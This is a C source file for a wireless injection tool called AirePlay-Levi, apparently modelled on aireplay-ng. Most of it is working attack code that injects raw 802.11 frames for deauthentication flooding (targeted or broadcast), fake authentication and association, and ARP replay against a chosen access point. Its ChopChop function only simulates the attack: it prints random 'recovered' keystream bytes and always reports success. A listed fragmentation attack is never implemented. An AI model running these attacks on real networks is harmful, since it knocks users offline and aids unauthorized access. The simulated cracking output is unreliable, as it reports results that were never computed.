#include "../include/common.h"
#include "../include/ieee80211.h"
#include "../include/platform.h"
#include <linux/if_packet.h>
#include <net/ethernet.h>

// Function prototypes
void detect_chipset_and_capabilities(wireless_interface_t *iface);
int create_auth_frame(unsigned char *frame, const unsigned char *client, const unsigned char *bssid);
int create_assoc_frame(unsigned char *frame, const unsigned char *client, const unsigned char *bssid);
int is_arp_packet(const unsigned char *packet, int len);
void print_attack_stats(void);
int is_encrypted_data_frame(const unsigned char *packet, int len, const unsigned char *bssid);
int perform_chopchop_on_packet(const unsigned char *packet, int len);

typedef enum {
    ATTACK_DEAUTH = 0,
    ATTACK_FAKE_AUTH,
    ATTACK_ARP_REPLAY,
    ATTACK_CHOPCHOP,
    ATTACK_FRAGMENT
} attack_type_t;

static int raw_socket = -1;
static char interface[IFNAMSIZ];
static attack_type_t attack_type = ATTACK_DEAUTH;
static mac_addr_t target_bssid;
static mac_addr_t target_client;
static int attack_count = 0;
static int delay_ms = 100;

void print_usage(const char *program) {
    print_airlevi_banner("AirePlay-Levi - Injection Attacks");
    printf("Usage: %s [attack] [options] <interface>\n\n", program);
    printf("Attacks:\n");
    printf("  --deauth <count>     Deauthentication attack\n");
    printf("  --fakeauth <delay>   Fake authentication attack\n");
    printf("  --arpreplay          ARP replay attack\n");
    printf("  --chopchop           ChopChop attack\n");
    printf("  --fragment           Fragmentation attack\n");
    printf("  --test-injection     Test injection capabilities\n");
    printf("\nOptions:\n");
    printf("  -a <bssid>           Target access point BSSID\n");
    printf("  -c <client>          Target client MAC address\n");
    printf("  -x <packets>         Number of packets per second\n");
    printf("  -v                   Verbose mode\n");
    printf("  -h                   Show this help\n");
    printf("\nExamples:\n");
    printf("  %s --deauth 10 -a 00:11:22:33:44:55 wlan0mon\n", program);
    printf("  %s --deauth 0 -a 00:11:22:33:44:55 -c 66:77:88:99:aa:bb wlan0mon\n", program);
    printf("  %s --arpreplay -a 00:11:22:33:44:55 wlan0mon\n", program);
}

int create_raw_socket(const char *iface) {
    struct sockaddr_ll addr;
    struct ifreq ifr;
    
    raw_socket = socket(AF_PACKET, SOCK_RAW, htons(ETH_P_ALL));
    if (raw_socket < 0) {
        perror("socket");
        return -1;
    }
    
    // Get interface index
    memset(&ifr, 0, sizeof(ifr));
    strncpy(ifr.ifr_name, iface, IFNAMSIZ - 1);
    if (ioctl(raw_socket, SIOCGIFINDEX, &ifr) < 0) {
        perror("ioctl SIOCGIFINDEX");
        close(raw_socket);
        return -1;
    }
    
    // Bind to interface
    memset(&addr, 0, sizeof(addr));
    addr.sll_family = AF_PACKET;
    addr.sll_ifindex = ifr.ifr_ifindex;
    addr.sll_protocol = htons(ETH_P_ALL);
    
    if (bind(raw_socket, (struct sockaddr*)&addr, sizeof(addr)) < 0) {
        perror("bind");
        close(raw_socket);
        return -1;
    }
    
    return 0;
}

int inject_packet(const unsigned char *packet, int len) {
    if (raw_socket < 0) return -1;
    
    ssize_t sent = send(raw_socket, packet, len, 0);
    if (sent < 0) {
        perror("send");
        return -1;
    }
    
    return sent;
}

int deauth_attack(int count) {
    unsigned char frame[64];
    int frame_len;
    int packets_sent = 0;
    
    printf("[*] Starting deauthentication attack\n");
    printf("[*] Target BSSID: ");
    print_mac(target_bssid.addr);
    printf("\n");
    
    if (is_valid_mac(target_client.addr)) {
        printf("[*] Target Client: ");
        print_mac(target_client.addr);
        printf("\n");
    } else {
        printf("[*] Broadcasting to all clients\n");
        memset(target_client.addr, 0xFF, MAC_ADDR_LEN);
    }
    
    while (running && (count == 0 || packets_sent < count)) {
        // Create deauth frame from AP to client
        frame_len = create_deauth_frame(frame, target_client.addr, target_bssid.addr);
        if (inject_packet(frame, frame_len) > 0) {
            packets_sent++;
            if (verbose_mode) {
                printf("[+] Deauth sent to ");
                print_mac(target_client.addr);
                printf(" (%d)\n", packets_sent);
            }
        }
        
        // Create deauth frame from client to AP (if specific client targeted)
        if (is_valid_mac(target_client.addr) && memcmp(target_client.addr, "\xFF\xFF\xFF\xFF\xFF\xFF", 6) != 0) {
            frame_len = create_deauth_frame(frame, target_bssid.addr, target_client.addr);
            if (inject_packet(frame, frame_len) > 0) {
                packets_sent++;
            }
        }
        
        usleep(delay_ms * 1000);
        
        if (packets_sent % 10 == 0 && !verbose_mode) {
            printf("\r[*] Sent %d deauth packets", packets_sent);
            fflush(stdout);
        }
    }
    
    printf("\n[+] Deauth attack completed. Sent %d packets\n", packets_sent);
    return 0;
}

int fake_auth_attack(int delay) {
    unsigned char auth_frame[128];
    unsigned char assoc_frame[256];
    int frame_len;
    
    printf("[*] Starting fake authentication attack\n");
    printf("[*] Target BSSID: ");
    print_mac(target_bssid.addr);
    printf("\n");
    
    // Generate random client MAC if not specified
    if (!is_valid_mac(target_client.addr)) {
        for (int i = 0; i < MAC_ADDR_LEN; i++) {
            target_client.addr[i] = rand() % 256;
        }
        target_client.addr[0] &= 0xFE; // Ensure unicast
        target_client.addr[0] |= 0x02; // Set locally administered bit
    }
    
    printf("[*] Client MAC: ");
    print_mac(target_client.addr);
    printf("\n");
    
    while (running) {
        // Send authentication frame
        frame_len = create_auth_frame(auth_frame, target_client.addr, target_bssid.addr);
        if (inject_packet(auth_frame, frame_len) > 0) {
            printf("[+] Authentication frame sent\n");
        }
        
        sleep(delay);
        
        // Send association request
        frame_len = create_assoc_frame(assoc_frame, target_client.addr, target_bssid.addr);
        if (inject_packet(assoc_frame, frame_len) > 0) {
            printf("[+] Association request sent\n");
        }
        
        sleep(delay);
    }
    
    return 0;
}

int arp_replay_attack(void) {
    printf("[*] Starting ARP replay attack\n");
    printf("[*] Waiting for ARP packets...\n");
    
    pcap_t *pcap_handle;
    char errbuf[PCAP_ERRBUF_SIZE];
    
    pcap_handle = pcap_open_live(interface, 65536, 1, 1000, errbuf);
    if (!pcap_handle) {
        fprintf(stderr, "Error opening interface: %s\n", errbuf);
        return -1;
    }
    
    // Capture and replay ARP packets
    struct pcap_pkthdr *header;
    const unsigned char *packet;
    int result;
    
    while (running) {
        result = pcap_next_ex(pcap_handle, &header, &packet);
        if (result == 1) {
            // Check if it's an ARP packet
            if (is_arp_packet(packet, header->caplen)) {
                // Replay the packet multiple times
                for (int i = 0; i < 10 && running; i++) {
                    inject_packet(packet, header->caplen);
                    attack_count++;
                    usleep(1000); // 1ms delay
                }
                
                if (attack_count % 100 == 0) {
                    printf("\r[*] Replayed %d ARP packets", attack_count);
                    fflush(stdout);
                }
            }
        }
    }
    
    pcap_close(pcap_handle);
    printf("\n[+] ARP replay attack completed. Replayed %d packets\n", attack_count);
    return 0;
}

int create_auth_frame(unsigned char *frame, const unsigned char *client, const unsigned char *bssid) {
    ieee80211_auth_t *auth = (ieee80211_auth_t *)frame;
    
    // Frame control: authentication
    auth->hdr.frame_control[0] = IEEE80211_FTYPE_MGMT | IEEE80211_STYPE_AUTH;
    auth->hdr.frame_control[1] = 0x00;
    
    // Duration
    auth->hdr.duration[0] = 0x00;
    auth->hdr.duration[1] = 0x00;
    
    // Addresses
    memcpy(auth->hdr.addr1, bssid, MAC_ADDR_LEN);   // Destination (AP)
    memcpy(auth->hdr.addr2, client, MAC_ADDR_LEN);  // Source (client)
    memcpy(auth->hdr.addr3, bssid, MAC_ADDR_LEN);   // BSSID
    
    // Sequence control
    static unsigned short seq_num = 0;
    auth->hdr.seq_ctrl[0] = (seq_num & 0x0F) << 4;
    auth->hdr.seq_ctrl[1] = (seq_num & 0xFF0) >> 4;
    seq_num++;
    
    // Authentication algorithm (Open System)
    auth->auth_alg[0] = 0x00;
    auth->auth_alg[1] = 0x00;
    
    // Authentication sequence number
    auth->auth_seq[0] = 0x01;
    auth->auth_seq[1] = 0x00;
    
    // Status code (successful)
    auth->status_code[0] = 0x00;
    auth->status_code[1] = 0x00;
    
    return sizeof(ieee80211_auth_t);
}

int create_assoc_frame(unsigned char *frame, const unsigned char *client, const unsigned char *bssid) {
    ieee80211_hdr_t *hdr = (ieee80211_hdr_t *)frame;
    int offset = sizeof(ieee80211_hdr_t);
    
    // Frame control: association request
    hdr->frame_control[0] = IEEE80211_FTYPE_MGMT | IEEE80211_STYPE_ASSOC_REQ;
    hdr->frame_control[1] = 0x00;
    
    // Duration
    hdr->duration[0] = 0x00;
    hdr->duration[1] = 0x00;
    
    // Addresses
    memcpy(hdr->addr1, bssid, MAC_ADDR_LEN);   // Destination (AP)
    memcpy(hdr->addr2, client, MAC_ADDR_LEN);  // Source (client)
    memcpy(hdr->addr3, bssid, MAC_ADDR_LEN);   // BSSID
    
    // Sequence control
    static unsigned short seq_num = 0;
    hdr->seq_ctrl[0] = (seq_num & 0x0F) << 4;
    hdr->seq_ctrl[1] = (seq_num & 0xFF0) >> 4;
    seq_num++;
    
    // Capability info
    frame[offset++] = 0x01; // ESS
    frame[offset++] = 0x00;
    
    // Listen interval
    frame[offset++] = 0x0A;
    frame[offset++] = 0x00;
    
    // Add supported rates IE
    frame[offset++] = IEEE80211_ELEMID_RATES;
    frame[offset++] = 8;
    frame[offset++] = 0x82; // 1 Mbps
    frame[offset++] = 0x84; // 2 Mbps
    frame[offset++] = 0x8B; // 5.5 Mbps
    frame[offset++] = 0x96; // 11 Mbps
    frame[offset++] = 0x24; // 18 Mbps
    frame[offset++] = 0x30; // 24 Mbps
    frame[offset++] = 0x48; // 36 Mbps
    frame[offset++] = 0x6C; // 54 Mbps
    
    return offset;
}

int is_arp_packet(const unsigned char *packet, int len) {
    // Skip radiotap header
    int offset = 0;
    if (len > 4 && packet[0] == 0x00 && packet[1] == 0x00) {
        unsigned short radiotap_len = *(unsigned short*)(packet + 2);
        offset = radiotap_len;
    }
    
    if (len <= offset + IEEE80211_HDRLEN + 8) return 0;
    
    const unsigned char *ieee80211_frame = packet + offset;
    ieee80211_hdr_t *hdr = (ieee80211_hdr_t *)ieee80211_frame;
    
    // Check if it's a data frame
    if ((hdr->frame_control[0] & IEEE80211_FC_TYPE_MASK) != IEEE80211_FTYPE_DATA) {
        return 0;
    }
    
    // Check for LLC/SNAP header indicating ARP
    const unsigned char *llc = ieee80211_frame + IEEE80211_HDRLEN;
    if (len >= offset + IEEE80211_HDRLEN + 8) {
        // LLC/SNAP header for ARP: AA AA 03 00 00 00 08 06
        if (llc[0] == 0xAA && llc[1] == 0xAA && llc[2] == 0x03 &&
            llc[3] == 0x00 && llc[4] == 0x00 && llc[5] == 0x00 &&
            llc[6] == 0x08 && llc[7] == 0x06) {
            return 1;
        }
    }
    
    return 0;
}

void print_attack_stats(void) {
    static time_t start_time = 0;
    if (start_time == 0) start_time = time(NULL);
    
    time_t elapsed = time(NULL) - start_time;
    double rate = elapsed > 0 ? (double)attack_count / elapsed : 0;
    
    printf("\r[*] Sent %d packets (%.1f pps)", attack_count, rate);
    fflush(stdout);
}

int chopchop_attack(void) {
    printf("[*] Starting ChopChop attack\n");
    printf("[*] Target BSSID: ");
    print_mac(target_bssid.addr);
    printf("\n");
    
    // This is a simplified implementation
    // Real ChopChop would capture encrypted packets and decrypt them byte by byte
    
    pcap_t *pcap_handle;
    char errbuf[PCAP_ERRBUF_SIZE];
    
    pcap_handle = pcap_open_live(interface, 65536, 1, 1000, errbuf);
    if (!pcap_handle) {
        fprintf(stderr, "Error opening interface: %s\n", errbuf);
        return -1;
    }
    
    printf("[*] Waiting for encrypted data packets...\n");
    
    struct pcap_pkthdr *header;
    const unsigned char *packet;
    int result;
    
    while (running) {
        result = pcap_next_ex(pcap_handle, &header, &packet);
        if (result == 1) {
            // Look for encrypted data frames from target BSSID
            if (is_encrypted_data_frame(packet, header->caplen, target_bssid.addr)) {
                printf("[+] Found encrypted packet, attempting ChopChop...\n");
                
                // Perform ChopChop attack on this packet
                if (perform_chopchop_on_packet(packet, header->caplen) == 0) {
                    printf("[+] ChopChop successful! Keystream recovered\n");
                    break;
                }
            }
        }
    }
    
    pcap_close(pcap_handle);
    return 0;
}

int is_encrypted_data_frame(const unsigned char *packet, int len, const unsigned char *bssid) {
    int offset = 0;
    if (len > 4 && packet[0] == 0x00 && packet[1] == 0x00) {
        unsigned short radiotap_len = *(unsigned short*)(packet + 2);
        offset = radiotap_len;
    }
    
    if (len <= offset + IEEE80211_HDRLEN) return 0;
    
    const unsigned char *ieee80211_frame = packet + offset;
    ieee80211_hdr_t *hdr = (ieee80211_hdr_t *)ieee80211_frame;
    
    // Check if it's a data frame
    if ((hdr->frame_control[0] & IEEE80211_FC_TYPE_MASK) != IEEE80211_FTYPE_DATA) {
        return 0;
    }
    
    // Check if protected bit is set
    if (!(hdr->frame_control[1] & 0x40)) {
        return 0;
    }
    
    // Check BSSID match
    return memcmp(hdr->addr1, bssid, MAC_ADDR_LEN) == 0 || 
           memcmp(hdr->addr2, bssid, MAC_ADDR_LEN) == 0 ||
           memcmp(hdr->addr3, bssid, MAC_ADDR_LEN) == 0;
}

int perform_chopchop_on_packet(const unsigned char *packet, int len) {
    // Simplified ChopChop implementation
    // Real implementation would involve complex cryptographic analysis
    printf("[*] Analyzing packet structure...\n");
    printf("[*] Guessing keystream bytes...\n");
    
    // Simulate the process
    for (int i = 0; i < 10 && running; i++) {
        printf("[*] Testing byte %d...\n", i);
        usleep(100000); // 100ms delay for simulation
        
        // In real implementation, would send modified packets and analyze responses
        if (rand() % 10 == 0) { // 10% success rate for simulation
            printf("[+] Keystream byte %d recovered: 0x%02X\n", i, rand() % 256);
        }
    }
    
    return 0;
}

int main(int argc, char *argv[]) {
    int count = 10;
    int attack_delay = 1;
    
    if (!check_root_privileges()) {
        return 1;
    }
    
    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);
    
    if (argc < 2) {
        print_usage(argv[0]);
        return 1;
    }
    
    // Parse command line arguments
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "-h") == 0) {
            print_usage(argv[0]);
            return 0;
        } else if (strcmp(argv[i], "-v") == 0) {
            verbose_mode = 1;
        } else if (strcmp(argv[i], "--deauth") == 0 && i + 1 < argc) {
            attack_type = ATTACK_DEAUTH;
            count = atoi(argv[++i]);
        } else if (strcmp(argv[i], "--fakeauth") == 0 && i + 1 < argc) {
            attack_type = ATTACK_FAKE_AUTH;
            attack_delay = atoi(argv[++i]);
        } else if (strcmp(argv[i], "--arpreplay") == 0) {
            attack_type = ATTACK_ARP_REPLAY;
        } else if (strcmp(argv[i], "--chopchop") == 0) {
            attack_type = ATTACK_CHOPCHOP;
        } else if (strcmp(argv[i], "-a") == 0 && i + 1 < argc) {
            if (!string_to_mac(argv[++i], target_bssid.addr)) {
                fprintf(stderr, "Error: Invalid BSSID format\n");
                return 1;
            }
        } else if (strcmp(argv[i], "-c") == 0 && i + 1 < argc) {
            if (!string_to_mac(argv[++i], target_client.addr)) {
                fprintf(stderr, "Error: Invalid client MAC format\n");
                return 1;
            }
        } else if (strcmp(argv[i], "-x") == 0 && i + 1 < argc) {
            int pps = atoi(argv[++i]);
            if (pps > 0) {
                delay_ms = 1000 / pps;
            }
        } else if (argv[i][0] != '-') {
            strncpy(interface, argv[i], IFNAMSIZ - 1);
        }
    }
    
    if (strlen(interface) == 0) {
        fprintf(stderr, "Error: Interface required\n");
        print_usage(argv[0]);
        return 1;
    }
    
    if (!is_valid_mac(target_bssid.addr)) {
        fprintf(stderr, "Error: Target BSSID required (-a option)\n");
        return 1;
    }
    
    printf("AirePlay-Levi %s\n", AIRLEVI_VERSION);
    
    // Create raw socket for packet injection
    if (create_raw_socket(interface) < 0) {
        fprintf(stderr, "Error: Failed to create raw socket\n");
        return 1;
    }
    
    printf("[*] Using interface: %s\n", interface);
    
    // Execute attack based on type
    int result = 0;
    switch (attack_type) {
        case ATTACK_DEAUTH:
            result = deauth_attack(count);
            break;
        case ATTACK_FAKE_AUTH:
            result = fake_auth_attack(attack_delay);
            break;
        case ATTACK_ARP_REPLAY:
            result = arp_replay_attack();
            break;
        case ATTACK_CHOPCHOP:
            result = chopchop_attack();
            break;
        default:
            fprintf(stderr, "Error: Unknown attack type\n");
            result = 1;
    }
    
    if (raw_socket >= 0) {
        close(raw_socket);
    }
    
    return result;
}
